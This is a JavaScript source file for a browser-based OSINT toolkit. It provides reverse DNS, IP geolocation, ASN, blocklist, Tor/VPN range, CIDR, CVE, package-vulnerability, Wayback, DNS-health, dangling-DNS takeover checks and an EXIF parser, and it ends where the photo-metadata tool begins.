/* KRYPTIK OSINT tools, part three: IP and network, research, DNS health, dangling DNS and photo metadata.
   Free public sources and local utilities. No KRYPTIK server. */
(function () {
  "use strict";
  var G = window, esc = G.Charts.esc, T = {};
  function U() { return G.Osint2.u; }
  function H() { return G.Osint.h; }
  function ip4(s) { return /^(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)$/.test(s); }
  function toInt(ip) { var p = ip.split(".").map(Number); return ((p[0] << 24) >>> 0) + (p[1] << 16) + (p[2] << 8) + p[3]; }
  function fromInt(n) { return [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join("."); }
  function inCidr(ip, c) { var a = c.split("/"), b = +a[1], mask = b === 0 ? 0 : (~((1 << (32 - b)) - 1)) >>> 0; return ((toInt(ip) & mask) >>> 0) === ((toInt(a[0]) & mask) >>> 0); }
  function sev(s) { return '<span class="sev ' + s[0] + '">' + esc(s[1]) + "</span>"; }
  function getJson(url, ms) { return H().timed(url, ms || 15000).then(function (r) { if (!r.ok) throw 0; return r.json(); }); }

  /* ---------- IP and network ---------- */
  T.rdns = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "IP addresses", "One IPv4 address per line", '<button class="btn pri" data-go type="button">Look up names</button>', "Finds the hostname an address announces (its PTR record). Useful for spotting mail servers, scanners and cloud hosts.");
    function go() {
      var ips = (body.querySelector("#t").value.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ip4).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 60);
      if (!ips.length) return out.innerHTML = u.card("Reverse DNS", '<div class="empty">Enter at least one IPv4 address.</div>');
      out.innerHTML = u.card("Reverse DNS", '<p class="muted">Asking…</p>');
      H().pool(ips, 8, function (ip) { return u.dnsRaw(ip.split(".").reverse().join(".") + ".in-addr.arpa", "PTR").then(function (j) { return ((j && j.Answer) || []).filter(function (a) { return a.type === 12; }).map(function (a) { return a.data.replace(/\.$/, ""); }); }); }).then(function (r) {
        out.innerHTML = u.card(ips.length + " addresses", ips.map(function (ip, i) { return '<div class="rule"><a class="mono" href="#/lookup/' + esc(ip) + '">' + esc(ip) + '</a><span class="muted" style="word-break:break-all;max-width:65%;text-align:right">' + esc((r[i] || []).join(", ") || "no name set") + "</span></div>"; }).join(""));
      });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };
  T.locate = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "IP address, website or place", "8.8.8.8, example.com or Colombo", "Show on a map", "Finds the city an IP address is registered to and opens it on a map. A website name is turned into its address first. A place name opens straight on a map.");
    u.run(body, pre, function (v) {
      v = String(v || "").trim(); if (!v) return out.innerHTML = u.card("Location", '<div class="empty">Enter an IP address, a website or a place.</div>');
      function maps(q, ll) {
        var enc = encodeURIComponent(q);
        return '<div class="filters" style="margin-top:12px"><a class="btn" target="_blank" rel="noopener noreferrer" href="' + (ll ? "https://www.openstreetmap.org/?mlat=" + ll[0] + "&mlon=" + ll[1] + "#map=10/" + ll[0] + "/" + ll[1] : "https://www.openstreetmap.org/search?query=" + enc) + '">Open on OpenStreetMap</a><a class="btn" target="_blank" rel="noopener noreferrer" href="' + (ll ? "https://www.google.com/maps?q=" + ll[0] + "," + ll[1] : "https://www.google.com/maps/search/?api=1&query=" + enc) + '">Open on Google Maps</a></div>';
      }
      var dom = H().cleanDomain(v), isIp = ip4(v);
      if (!isIp && !dom) return out.innerHTML = u.card("Place on a map", '<p class="muted">That is not an IP address or a website, so it is treated as a place name. Nothing is sent from KRYPTIK.</p>' + maps(v));
      out.innerHTML = u.card("Location", '<p class="muted">Asking…</p>');
      (isIp ? Promise.resolve(v) : u.dnsRaw(dom, "A").then(function (j) { var a = ((j && j.Answer) || []).filter(function (x) { return x.type === 1 && ip4(x.data); })[0]; if (!a) throw 0; return a.data; })).then(function (ip) {
        return getJson("https://ipwho.is/" + encodeURIComponent(ip), 12000).then(function (j) {
          if (!j || j.success === false) throw 0;
          var ll = j.latitude != null && j.longitude != null ? [j.latitude, j.longitude] : null, c = j.connection || {}, tz = j.timezone || {};
          var rows = [["Address", ip + (isIp ? "" : " (the address of " + dom + ")")], ["Country", j.country], ["Region", j.region], ["City", j.city], ["Time zone", tz.id ? tz.id + " (UTC" + (tz.utc || "") + ")" : ""], ["Network owner", c.org || c.isp], ["Network number", c.asn ? "AS" + c.asn : ""], ["Kind of network", c.type]].filter(function (r) { return r[1]; });
          out.innerHTML = u.card((j.city ? j.city + ", " : "") + (j.country || "Location"), rows.map(function (r) { return '<div class="rule"><b>' + esc(r[0]) + '</b><span>' + esc(r[1]) + "</span></div>"; }).join("") + (ll ? maps(ip, ll) : "") + '<p class="muted" style="margin-top:12px">An address location is a guess made from registration data. It is often the provider\'s data centre or the middle of a region, never a street address, and it is wrong for VPNs, mobile networks and companies that move addresses between countries.</p>');
        });
      }).catch(function () { out.innerHTML = u.card("Location", '<div class="empty">No location came back. The name may have no address, or the free location service is busy. Try again in a minute.</div>'); });
    });
  };
  /* ---------- Package check: known vulnerabilities in a software package version, from OSV.dev ---------- */
  var ECO = ["npm", "PyPI", "Go", "Maven", "crates.io", "NuGet", "RubyGems", "Packagist", "Pub", "Hex", "Debian", "Alpine"];
  function fixedIn(v, pkg, eco) {
    var out = [];
    (v.affected || []).forEach(function (a) {
      if (!a.package || a.package.ecosystem !== eco || String(a.package.name).toLowerCase() !== String(pkg).toLowerCase()) return;
      (a.ranges || []).forEach(function (r) { (r.events || []).forEach(function (e) { if (e.fixed && out.indexOf(e.fixed) < 0) out.push(e.fixed); }); });
    });
    return out.slice(0, 4);
  }
  T.pkg = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form id="pkf" class="sub" autocomplete="off"><label class="sr" for="pke">Ecosystem</label><select id="pke">' + ECO.map(function (e) { return "<option>" + esc(e) + "</option>"; }).join("") + '</select><label class="sr" for="pkn">Package name</label><input id="pkn" placeholder="Package name, like lodash" required><label class="sr" for="pkv">Version</label><input id="pkv" placeholder="Version, like 4.17.15"><button class="btn pri" type="submit">Check package</button></form><p class="muted" style="margin:8px 0 0">Lists the known security problems for a software package, from the free OSV.dev database. Leave the version empty to see every known problem. Only the package name and version are sent to OSV.dev.</p></div>';
    var f = body.querySelector("#pkf");
    function go() {
      var eco = body.querySelector("#pke").value, name = body.querySelector("#pkn").value.trim(), ver = body.querySelector("#pkv").value.trim();
      if (!name || name.length > 214) return out.innerHTML = u.card("Package check", '<div class="empty">Enter a package name.</div>');
      out.innerHTML = u.card("Package check", '<p class="muted">Asking OSV.dev…</p>');
      var q = { package: { name: name, ecosystem: eco } }; if (ver) q.version = ver;
      H().timed("https://api.osv.dev/v1/query", 20000, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(q) }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) {
        var vs = (j && j.vulns) || [];
        if (!vs.length) return out.innerHTML = u.card("No known problems found", '<p class="muted">OSV.dev lists nothing for ' + esc(name) + (ver ? " " + esc(ver) : "") + " in " + esc(eco) + ". That does not make it safe: a new flaw may not be listed yet, and the name or version may be spelled differently there.</p>");
        vs.sort(function (a, b) { return String(b.published || "") < String(a.published || "") ? -1 : 1; });
        out.innerHTML = u.card(vs.length + " known " + (vs.length === 1 ? "problem" : "problems") + " for " + name + (ver ? " " + ver : ""), vs.slice(0, 40).map(function (v) {
          var cves = (v.aliases || []).filter(function (a) { return /^CVE-/.test(a); }), fx = fixedIn(v, name, eco);
          return '<div class="rule"><b>' + esc(v.id) + '</b><span style="flex:1;min-width:0">' + esc(String(v.summary || "").slice(0, 200) || "No summary") +
            '<br><span class="muted" style="font-size:12.5px">' + (v.published ? "published " + esc(String(v.published).slice(0, 10)) : "") + (fx.length ? ", fixed in " + esc(fx.join(", ")) : ", no fixed version listed") + "</span></span>" +
            '<span style="display:flex;gap:8px;flex-wrap:wrap">' + cves.slice(0, 2).map(function (c) { return '<a class="btn" href="#/vulns/' + esc(c) + '">' + esc(c) + "</a>"; }).join("") + '<a class="btn" target="_blank" rel="noopener noreferrer" href="https://osv.dev/vulnerability/' + encodeURIComponent(v.id) + '">OSV.dev</a></span></div>';
        }).join("") + (vs.length > 40 ? '<p class="muted">Showing the newest 40 of ' + vs.length + ".</p>" : "") + '<p class="muted" style="margin-top:10px;font-size:12.5px">Data: <a href="https://osv.dev/" target="_blank" rel="noopener noreferrer">OSV.dev</a>. Each record links to its original source and keeps that source\'s licence.</p>');
      }).catch(function () { out.innerHTML = u.card("Package check", '<div class="empty">OSV.dev did not answer. Check the ecosystem and the name, or try again in a minute.</div>'); });
    }
    f.onsubmit = function (e) { e.preventDefault(); go(); };
    if (pre) { var m = String(pre).split(/[\s@]+/); if (m.length >= 1) body.querySelector("#pkn").value = m[0]; if (m[1]) body.querySelector("#pkv").value = m[1]; go(); }
  };
  T.asn = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "IP address or AS number", "8.8.8.8 or AS15169", "Look up network", "Uses RIPEstat. Shows who owns the network, the address range it sits in, and the abuse contact for reporting.");
    u.run(body, pre, function (v) {
      v = String(v).trim().toUpperCase(); var isAs = /^AS?\d+$/.test(v), res = isAs ? "AS" + v.replace(/\D/g, "") : v.toLowerCase();
      if (!isAs && !ip4(res)) return out.innerHTML = u.card("Network", '<div class="empty">Enter an IPv4 address or an AS number such as AS15169.</div>');
      out.innerHTML = u.card("Network", '<p class="muted">Asking RIPEstat…</p>');
      var R = "https://stat.ripe.net/data/";
      var first = isAs ? Promise.resolve({ asn: res.slice(2), prefix: "" }) : getJson(R + "network-info/data.json?resource=" + res).then(function (j) { var d = j.data || {}; return { asn: (d.asns || [])[0] || "", prefix: d.prefix || "" }; });
      first.then(function (n) {
        if (!n.asn) return out.innerHTML = u.card("Network", '<p class="muted">No network announces that address right now.</p>');
        return Promise.all([getJson(R + "as-overview/data.json?resource=AS" + n.asn), getJson(R + "announced-prefixes/data.json?resource=AS" + n.asn).catch(function () { return null; }), isAs ? null : getJson(R + "abuse-contact-finder/data.json?resource=" + res).catch(function () { return null; })]).then(function (r) {
          var ov = r[0].data || {}, pf = r[1] && r[1].data ? r[1].data.prefixes || [] : [], ab = r[2] && r[2].data ? (r[2].data.abuse_contacts || []) : [];
          var v4 = pf.filter(function (p) { return p.prefix.indexOf(":") < 0; });
          out.innerHTML = u.card("AS" + esc(n.asn), u.kv([["Holder", ov.holder || ""], ["Announced now", ov.announced ? "yes" : "no"], ["Address range", n.prefix], ["Abuse contact", ab.join(", ")], ["IPv4 prefixes announced", v4.length], ["IPv6 prefixes announced", pf.length - v4.length]]), "RIPEstat") +
            (v4.length ? u.card("IPv4 ranges this network announces", '<div class="tags">' + v4.slice(0, 80).map(function (p) { return '<span class="pill mono">' + esc(p.prefix) + "</span>"; }).join("") + "</div>" + (v4.length > 80 ? '<p class="muted">Showing 80 of ' + v4.length + ".</p>" : "")) : "");
        });
      }).catch(function () { out.innerHTML = u.card("Network", '<p class="muted">RIPEstat did not answer. Try again in a minute.</p>'); });
    });
  };
  var DNSBL = [["bl.spamcop.net", "SpamCop"], ["dnsbl.dronebl.org", "DroneBL"], ["psbl.surriel.com", "Passive Spam Block List"], ["all.s5h.net", "s5h.net"], ["dnsbl-1.uceprotect.net", "UCEPROTECT level 1"]];
  T.dnsbl = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "IP address", "203.0.113.5", "Check blocklists", "Checks five public email blocklists. Spamhaus is not included because it refuses lookups through shared public DNS. A listing does not mean the address is malicious today.");
    u.run(body, pre, function (v) {
      v = String(v).trim(); if (!ip4(v)) return out.innerHTML = u.card("Blocklists", '<div class="empty">Enter an IPv4 address.</div>');
      out.innerHTML = u.card("Blocklists", '<p class="muted">Checking five lists…</p>'); var rev = v.split(".").reverse().join(".");
      H().pool(DNSBL, 5, function (z) { return u.dnsRaw(rev + "." + z[0], "A").then(function (j) { var a = ((j && j.Answer) || []).filter(function (x) { return x.type === 1 && /^127\./.test(x.data); }); return { ok: !!j, listed: a.length > 0, code: a[0] && a[0].data }; }); }).then(function (r) {
        var n = r.filter(function (x) { return x && x.listed; }).length;
        out.innerHTML = u.card(n ? "Listed on " + n + " of " + DNSBL.length : "Not listed on any of " + DNSBL.length, DNSBL.map(function (z, i) { var x = r[i] || {}; return '<div class="rule"><b>' + z[1] + "</b>" + (x.ok === false ? '<span class="muted">no answer</span>' : x.listed ? sev(["critical", "listed"]) : '<span class="muted">clean</span>') + "</div>"; }).join("") + '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://check.spamhaus.org/results/?query=' + encodeURIComponent(v) + '">Check Spamhaus yourself</a> <a class="btn" href="#/lookup/' + esc(v) + '">Full lookup</a></p>');
      });
    });
  };
  T.netcheck = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "IP addresses", "One IPv4 address per line", '<button class="btn pri" data-go type="button">Check addresses</button>', "Tells you which of your addresses are Tor exit or entry nodes, commercial VPN servers (NordVPN, Mullvad, Proton, Surfshark, Private Internet Access), Apple iCloud Private Relay, or belong to AWS, Google Cloud, Oracle, DigitalOcean, Fastly or Cloudflare. IPv4 only. The lists refresh with each data update.");
    function go() {
      var ips = (body.querySelector("#t").value.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ip4).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 200);
      if (!ips.length) return out.innerHTML = u.card("Network check", '<div class="empty">Enter at least one IPv4 address.</div>');
      out.innerHTML = u.card("Network check", '<p class="muted">Loading the range lists…</p>');
      fetch("data/netintel.json", { cache: "no-cache" }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (N) {
        var tor = {}; (N.tor || []).forEach(function (x) { tor[x] = 1; });
        var rows = ips.map(function (ip) {
          var f = []; if (tor[ip]) f.push(["Tor exit node", "critical"]);
          function hit(list) { return (list || []).some(function (c) { return inCidr(ip, Array.isArray(c) ? c[0] : c); }); }
          if (hit(N.torguard)) f.push(["Tor entry relay", "high"]);
          var VN = { nord: "NordVPN server", mullvad: "Mullvad VPN server", proton: "Proton VPN server", surfshark: "Surfshark VPN server", pia: "Private Internet Access VPN server" };
          Object.keys(N.vpn || {}).forEach(function (k) { if (hit(N.vpn[k])) f.push([VN[k] || k, "medium"]); });
          if (hit(N.icloud)) f.push(["Apple iCloud Private Relay", "low"]);
          var a = (N.aws || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (a) f.push(["AWS " + a[1], "low"]);
          var g = (N.gcp || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (g) f.push(["Google Cloud " + g[1], "low"]);
          var oc = (N.oracle || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (oc) f.push(["Oracle Cloud " + oc[1], "low"]);
          if (hit(N.do)) f.push(["DigitalOcean", "low"]);
          if (hit(N.fastly)) f.push(["Fastly", "low"]);
          if (hit(N.cf)) f.push(["Cloudflare", "low"]);
          return { ip: ip, f: f };
        });
        var hit = rows.filter(function (r) { return r.f.length; }).length;
        out.innerHTML = u.card(hit + " of " + ips.length + " matched", (N.tor && N.tor.length ? "" : '<p class="muted">The Tor exit list is empty in this data update, so Tor results are unavailable.</p>') + rows.map(function (r) { return '<div class="rule"><a class="mono" href="#/lookup/' + esc(r.ip) + '">' + esc(r.ip) + "</a><span>" + (r.f.length ? r.f.map(function (x) { return '<span class="sev ' + x[1] + '" style="margin-left:6px">' + esc(x[0]) + "</span>"; }).join("") : '<span class="muted">no match</span>') + "</span></div>"; }).join(""), "lists updated " + esc((N.updated || "").slice(0, 10)));
      }).catch(function () { out.innerHTML = u.card("Network check", '<p class="muted">The range lists are not available yet. They are built with each data update.</p>'); });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };
  T.cidr = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form data-f class="sub"><label class="sr" for="t">Range</label><input id="t" placeholder="10.20.0.0/22" required><input id="c" placeholder="Is this IP inside? (optional)"><button class="btn pri" type="submit">Calculate</button></form><p class="muted">IPv4 only. Works out the first and last address and how many addresses the range holds.</p></div>';
    u.run(body, pre, function (v) {
      v = String(v).trim(); var m = /^((?:\d{1,3}\.){3}\d{1,3})\/(\d{1,2})$/.exec(v);
      if (!m || !ip4(m[1]) || +m[2] > 32) return out.innerHTML = u.card("Range", '<div class="empty">Enter a range like 10.20.0.0/22.</div>');
      var b = +m[2], size = Math.pow(2, 32 - b), net = b === 0 ? 0 : (toInt(m[1]) & ((~((1 << (32 - b)) - 1)) >>> 0)) >>> 0, last = net + size - 1, chk = (body.querySelector("#c").value || "").trim();
      out.innerHTML = u.card(esc(fromInt(net) + "/" + b), u.kv([["First address", fromInt(net)], ["Last address", fromInt(last)], ["Addresses in the range", size.toLocaleString()], ["Usable hosts", size > 2 ? (size - 2).toLocaleString() : size.toLocaleString()], ["Subnet mask", fromInt(b === 0 ? 0 : (~((1 << (32 - b)) - 1)) >>> 0)], ["Private range", /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(fromInt(net)) ? "yes" : "no"], chk ? ["Is " + chk + " inside", ip4(chk) ? (inCidr(chk, fromInt(net) + "/" + b) ? "yes" : "no") : "not a valid IPv4 address"] : ["", ""]]));
    });
  };

  /* ---------- research ---------- */
  T.cve = function (pre, body, out, ctx) {
    var u = U();
    body.innerHTML = u.fld("t", "CVE ID", "CVE-2021-44228", "Look up", "Combines the US National Vulnerability Database, the FIRST exploit-prediction score and CISA's exploited list.");
    u.run(body, pre, function (v) {
      var id = String(v).trim().toUpperCase(); if (!/^CVE-\d{4}-\d{4,}$/.test(id)) return out.innerHTML = u.card("CVE", '<div class="empty">Enter an ID like CVE-2021-44228.</div>');
      out.innerHTML = u.card(esc(id), '<p class="muted">Asking the NVD and FIRST…</p>');
      Promise.all([getJson("https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=" + id, 20000).catch(function () { return null; }), getJson("https://api.first.org/data/v1/epss?cve=" + id).catch(function () { return null; })]).then(function (r) {
        var c = r[0] && r[0].vulnerabilities && r[0].vulnerabilities[0] ? r[0].vulnerabilities[0].cve : null, e = r[1] && r[1].data && r[1].data[0], kev = ((ctx && ctx.D && ctx.D.kev) || []).filter(function (k) { return k.id === id; })[0];
        if (!c && !e && !kev) return out.innerHTML = u.card(esc(id), '<p class="muted">No record found. The ID may be reserved, brand new, or a typo.</p>');
        var d = c ? (c.descriptions || []).filter(function (x) { return x.lang === "en"; })[0] : null, m = c && c.metrics ? (c.metrics.cvssMetricV31 || c.metrics.cvssMetricV40 || c.metrics.cvssMetricV30 || [])[0] : null, cv = m ? m.cvssData : null;
        var sv = cv ? String(cv.baseSeverity || "").toLowerCase() : "", cwe = c && c.weaknesses && c.weaknesses[0] ? c.weaknesses[0].description[0].value : "";
        out.innerHTML = u.card(esc(id), (cv ? '<p><span class="sev ' + (sv === "critical" ? "critical" : sv === "high" ? "high" : sv === "medium" ? "medium" : "low") + '">' + esc(sv) + " " + cv.baseScore + "</span> " + esc(cv.vectorString || "") + "</p>" : "") + (d ? "<p>" + esc(d.value) + "</p>" : '<p class="muted">The NVD description is not available right now.</p>') +
          u.kv([["Published", c ? (c.published || "").slice(0, 10) : ""], ["Last modified", c ? (c.lastModified || "").slice(0, 10) : ""], ["Weakness", cwe], ["Exploit probability (30 days)", e ? (e.epss * 100).toFixed(2) + " percent, higher than " + (e.percentile * 100).toFixed(0) + " percent of all CVEs" : "not scored"], ["CISA exploited list", kev ? "Yes, added " + kev.added + (kev.ransom ? ", used in ransomware" : "") : "Not on the list"]]) +
          (kev ? '<p style="margin-top:10px"><a class="btn pri" href="#/vulns/' + esc(id) + '">Open fix plan in KRYPTIK</a></p>' : "")) +
          (c && c.references && c.references.length ? u.card("References", c.references.slice(0, 10).map(function (x) { return '<div class="rule"><a href="' + esc(/^https?:/.test(x.url) ? x.url : "#") + '" target="_blank" rel="noopener noreferrer" style="word-break:break-all">' + esc(x.url) + "</a></div>"; }).join(""), c.references.length + " total") : "");
      });
    });
  };
  T.wayback = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Domain", "example.com", "Show history", "Uses the Internet Archive. Shows the first copy the archive ever saved, then copies from later years, so you can see what the site used to be.");
    u.run(body, pre, function (v) {
      var d = H().cleanDomain(v); if (!d) return out.innerHTML = u.card("History", '<div class="empty">Enter a domain like example.com.</div>');
      out.innerHTML = u.card("History", '<p class="muted">Asking the Internet Archive…</p>');
      var cy = new Date().getFullYear(), yrs = [1996, 2000, 2005, 2010, 2015, 2020, cy].filter(function (y) { return y <= cy; });
      // Asking for a date before the web existed returns the earliest copy the archive holds, which is the true first save.
      function ask(y, again) {
        return getJson("https://archive.org/wayback/available?url=" + encodeURIComponent(d) + "&timestamp=" + y + "0101", 15000).then(function (j) {
          if (j && j.error && !again) return ask(y, 1);
          var c = j && j.archived_snapshots && j.archived_snapshots.closest; return c && c.available ? { y: y, ts: c.timestamp, url: c.url.replace(/^http:/, "https:") } : null;
        }).catch(function () { return again ? null : ask(y, 1); });
      }
      H().pool(yrs, 4, function (y) { return ask(y); }).then(function (r) {
        var seen = {}, snaps = r.filter(Boolean).filter(function (s) { if (seen[s.ts]) return false; seen[s.ts] = 1; return true; }).sort(function (a, b) { return a.ts < b.ts ? -1 : 1; });
        var first = r[0] ? snaps[0] : null, fd = function (t) { return t.slice(0, 4) + "-" + t.slice(4, 6) + "-" + t.slice(6, 8); };
        out.innerHTML = u.card(snaps.length ? (first ? "First saved " + fd(first.ts) : "Saved copies found") + ", " + snaps.length + " snapshot" + (snaps.length === 1 ? "" : "s") + " listed" : "No saved copies found",
          (snaps.length ? snaps.map(function (s, i) { return '<div class="rule"><b>' + (i === 0 && first ? "First ever" : s.ts.slice(0, 4)) + '</b><span class="muted">' + fd(s.ts) + '</span><a class="btn" target="_blank" rel="noopener noreferrer" href="' + esc(s.url) + '">View</a></div>'; }).join("") + '<p class="muted" style="margin-top:8px">Taken from the Internet Archive. It is the closest saved copy to each date, so a site that was saved rarely shows fewer rows.</p>' : '<p class="muted">The archive has no copy of this domain. That can also mean it was never crawled, not that the site never existed.</p>') + '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://web.archive.org/web/*/' + encodeURIComponent(d) + '">Open the full calendar</a></p>');
      });
    });
  };

  /* ---------- DNS health and dangling DNS ---------- */
  T.dnssec = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Domain", "yourcompany.com", "Check DNS health", "Checks the basics that keep a domain from being hijacked or misdirected.");
    u.run(body, pre, function (v) {
      var d = H().cleanDomain(v); if (!d) return out.innerHTML = u.card("DNS health", '<div class="empty">Enter a domain like example.com.</div>');
      out.innerHTML = u.card("DNS health", '<p class="muted">Checking…</p>');
      var rnd = "kryptik-" + Math.random().toString(36).slice(2, 9);
      Promise.all([u.dnsRaw(d, "DS"), u.dnsRaw(d, "A"), u.dnsRaw(d, "NS"), u.dnsRaw(d, "CAA"), u.dnsRaw(d, "SOA"), u.dnsRaw(rnd + "." + d, "A")]).then(function (r) {
        if (r[1] && r[1].Status === 3) return out.innerHTML = u.card("DNS health for " + esc(d), '<p><span class="sev high">does not exist</span> This domain is not registered or has no DNS records.</p>');
        var has = function (j, t) { return ((j && j.Answer) || []).filter(function (a) { return a.type === t; }); }, ds = has(r[0], 43), ns = has(r[2], 2), caa = has(r[3], 257), soa = has(r[4], 6)[0], wild = has(r[5], 1).length > 0;
        var rows = [
          ["DNSSEC", ds.length ? (r[1] && r[1].AD ? "good" : "partial") : "missing", ds.length ? (r[1] && r[1].AD ? "Signed and validated." : "A DS record exists but validation did not pass. Check the keys.") : "The zone is not signed, so forged answers are possible."],
          ["Name servers", ns.length >= 2 ? "good" : "weak", ns.length + " listed" + (ns.length < 2 ? ". Use at least two, on different networks." : ".")],
          ["CAA records", caa.length ? "good" : "missing", caa.length ? "Limits who may issue certificates." : "Anyone may be asked to issue a certificate. Add CAA to restrict it."],
          ["Wildcard DNS", wild ? "note" : "good", wild ? "Random names resolve. This hides typos and can hide takeovers." : "Random names do not resolve."]
        ];
        out.innerHTML = u.card("DNS health for " + esc(d), rows.map(function (x) { return '<div class="rule"><b>' + x[0] + '</b><span class="sev ' + (x[1] === "good" ? "low" : x[1] === "note" ? "medium" : "high") + '">' + x[1] + '</span><span class="muted" style="flex:1 1 100%;order:3;font-weight:400">' + esc(x[2]) + "</span></div>"; }).join("") + (soa ? '<div class="rule"><b>Zone contact</b><span class="muted">' + esc(String(soa.data).split(" ").slice(0, 2).join(" ")) + "</span></div>" : ""));
      });
    });
  };
  var TAKE = ["github.io", "herokuapp.com", "herokudns.com", "azurewebsites.net", "cloudapp.net", "trafficmanager.net", "blob.core.windows.net", "cloudfront.net", "s3.amazonaws.com", "s3-website", "elasticbeanstalk.com", "wordpress.com", "shopify.com", "myshopify.com", "fastly.net", "pantheonsite.io", "zendesk.com", "readme.io", "ghost.io", "surge.sh", "netlify.app", "bitbucket.io", "unbouncepages.com", "helpscoutdocs.com", "cargocollective.com", "statuspage.io", "uservoice.com", "webflow.io", "tumblr.com"];
  T.dangling = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "Hostnames", "One hostname per line, such as the output of the Subdomains tool", '<button class="btn pri" data-go type="button">Check for takeovers</button>', "Looks for names that point at a service that no longer exists, which an attacker could register and use to impersonate you. Only check names you own.");
    function go() {
      var hs = body.querySelector("#t").value.split(/\s+/).map(function (x) { return x.trim().toLowerCase().replace(/\.$/, ""); }).filter(function (x) { return /^([a-z0-9_-]+\.)+[a-z]{2,}$/.test(x); }).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 80);
      if (!hs.length) return out.innerHTML = u.card("Takeover check", '<div class="empty">Enter at least one hostname.</div>');
      out.innerHTML = u.card("Takeover check", '<p class="muted">Checking ' + hs.length + " names…</p>");
      H().pool(hs, 6, function (h) {
        return u.dnsRaw(h, "CNAME").then(function (j) {
          var c = ((j && j.Answer) || []).filter(function (a) { return a.type === 5; })[0]; if (!c) return { h: h, s: "ok", n: "No CNAME" };
          var t = c.data.replace(/\.$/, ""); return u.dnsRaw(t, "A").then(function (k) { var gone = k && k.Status === 3, svc = TAKE.filter(function (x) { return t.indexOf(x) >= 0; })[0]; return gone ? { h: h, s: "high", n: "Points to " + t + ", which does not exist. Remove the record or reclaim the service." } : svc ? { h: h, s: "medium", n: "Points to " + t + " (" + svc + "). Confirm that account is still yours." } : { h: h, s: "ok", n: "Points to " + t }; });
        });
      }).then(function (r) {
        var bad = r.filter(function (x) { return x && x.s !== "ok"; }).sort(function (a, b) { return a.s < b.s ? -1 : 1; });
        out.innerHTML = u.card(bad.length ? bad.length + " to review" : "Nothing risky found", (bad.length ? bad : r.filter(Boolean).slice(0, 15)).map(function (x) { return '<div class="rule"><b style="word-break:break-all">' + esc(x.h) + "</b>" + (x.s === "ok" ? '<span class="muted">fine</span>' : '<span class="sev ' + (x.s === "high" ? "critical" : "medium") + '">' + (x.s === "high" ? "dangling" : "check") + "</span>") + '<span class="muted" style="flex:1 1 100%;order:3;font-weight:400">' + esc(x.n) + "</span></div>"; }).join(""));
      });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };

  /* ---------- photo metadata ---------- */
  function parseExif(buf) {
    var v = new DataView(buf); if (v.byteLength < 4 || v.getUint16(0) !== 0xFFD8) return null; var off = 2;
    while (off + 4 < v.byteLength) { var m = v.getUint16(off); if ((m & 0xFF00) !== 0xFF00) break; var len = v.getUint16(off + 2); if (m === 0xFFE1 && v.getUint32(off + 4) === 0x45786966) return tiff(v, off + 10); off += 2 + len; }
    return {};
  }
  function tiff(v, s) {
    var le = v.getUint16(s) === 0x4949, u16 = function (o) { return v.getUint16(o, le); }, u32 = function (o) { return v.getUint32(o, le); }, SZ = { 1: 1, 2: 1, 3: 2, 4: 4, 5: 8, 7: 1, 9: 4, 10: 8 };
    function val(t, c, o) {
      if (t === 2) { var s2 = ""; for (var i = 0; i < c - 1; i++) s2 += String.fromCharCode(v.getUint8(o + i)); return s2.trim(); }
      var a = []; for (var k = 0; k < Math.min(c, 8); k++) { if (t === 3) a.push(u16(o + k * 2)); else if (t === 4) a.push(u32(o + k * 4)); else if (t === 5) { var d = u32(o + k * 8 + 4); a.push(d ? u32(o + k * 8) / d : 0); } else if (t === 1 || t === 7) a.push(v.getUint8(o + k)); }
      return a.length === 1 ? a[0] : a;
    }
    function ifd(o) { var st = {}, n = u16(o); for (var i = 0; i < n; i++) { var e = o + 2 + i * 12, tag = u16(e), t = u16(e + 2), c = u32(e + 4), sz = (SZ[t] || 1) * c, vo = sz > 4 ? s + u32(e + 8) : e + 8; try { st[tag] = val(t, c, vo); } catch (x) { } } return st; }
    var i0 = ifd(s + u32(s + 4)), ex = i0[0x8769] ? ifd(s + i0[0x8769]) : {}, gp = i0[0x8825] ? ifd(s + i0[0x8825]) : {};
    function dec(a, ref) { if (!Array.isArray(a) || a.length < 3) return null; var d = a[0] + a[1] / 60 + a[2] / 3600; return (ref === "S" || ref === "W") ? -d : d; }
    return { make: i0[0x010F], model: i0[0x0110], software: i0[0x0131], date: ex[0x9003] || i0[0x0132], lens: ex[0xA434], iso: ex[0x8827], lat: dec(gp[2], gp[1]), lon: dec(gp[4], gp[3]), alt: gp[6] };
  }
  T.exif = function (pre, body, out) {
    var u = U();
